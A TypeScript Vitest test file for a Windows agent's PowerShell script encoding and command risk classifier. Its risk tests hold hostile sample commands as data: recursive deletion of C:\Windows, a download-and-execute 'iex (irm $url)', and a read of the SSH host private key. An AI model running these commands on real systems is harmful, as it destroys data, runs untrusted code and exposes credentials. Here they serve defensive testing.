import { describe, expect, it } from "vitest";
import { commandToWriteAgain, powerShellScript, windowsAgentCommand } from "../powershell-script";
import { classifyCommandRisk } from "../risk-classifier";
import { windowsPowerShellCommand, windowsTemplateCommand } from "../template-command";

const program = (command: string) => Buffer.from(windowsAgentCommand(command).split("-EncodedCommand ")[1] ?? "", "base64").toString("utf16le");
const risk = (script: string) => classifyCommandRisk(`#!powershell\n${script}`, "WINDOWS");

describe("a PowerShell script for a Windows server", () => {
  it("is a command that begins with its own line, and reaches the Agent encoded, as it was written", () => {
    const script = "$name = '中文 %PATH% & | > ^'\r\n\"$name\"\n";
    for (const first of ["#!powershell", "  #! PowerShell.exe  ", "\n#!powershell"]) {
      expect(powerShellScript(`${first}\n${script}`)).toBe(script);
      expect(program(`${first}\n${script}`)).toBe(script);
    }
    expect(windowsAgentCommand("#!powershell\nGet-Date")).toMatch(/^powershell\.exe -NoProfile -NonInteractive -ExecutionPolicy Bypass -EncodedCommand [\w+/]+=*$/);
  });

  it.each(["Get-Date", "powershell -Command \"Get-Date\"", "#!/bin/sh\necho", "#!powershell-core\nGet-Date", "echo #!powershell\nGet-Date"])("does not take %j for one", (command) => {
    expect(powerShellScript(command)).toBeNull();
    expect(windowsAgentCommand(command)).toBe(command);
  });

  it("is judged by every one of its lines", () => {
    expect(risk("Get-Service\n\nGet-Process | Sort-Object CPU | Select-Object -First 5\n")).toMatchObject({ level: "low", reasons: ["low.windows_readonly"] });
    expect(risk("Get-Service\nRestart-Service -Name Spooler")).toMatchObject({ level: "medium" });
    expect(risk("Get-Date\nRemove-Item -Recurse -Force C:\\Windows")).toMatchObject({ level: "critical", denylisted: true });
    expect(risk("$url = 'https://example.com/x.ps1'\niex (irm $url)")).toMatchObject({ level: "critical" });
    expect(risk("Get-Date\nGet-Content C:\\ProgramData\\ssh\\ssh_host_rsa_key")).toMatchObject({ sensitivePath: true });
  });

  it("is what a filed service action becomes in the command box, which runs it as it ran before", () => {
    const filed = windowsPowerShellCommand("Restart-Service -Name 'Spooler'");
    const again = commandToWriteAgain(filed);
    expect(again).toMatch(/^#!powershell\n\$ErrorActionPreference = 'Stop';.*\nRestart-Service -Name 'Spooler'$/);
    expect(windowsAgentCommand(again)).toBe(filed);
    // A deployment's values are put in place, and what was typed stays as it is.
    expect(commandToWriteAgain(windowsTemplateCommand("echo !VCH_DEPLOY_ARG_1!", ["v1"]))).toBe("echo v1");
    expect(commandToWriteAgain("#!powershell\nGet-Date")).toBe("#!powershell\nGet-Date");
  });

  it("reads nothing with what only cmd.exe would read with", () => {
    expect(classifyCommandRisk("sc query Spooler", "WINDOWS").level).toBe("low");
    // Set-Content: it writes a file.
    expect(risk("sc query Spooler").level).toBe("medium");
  });
});
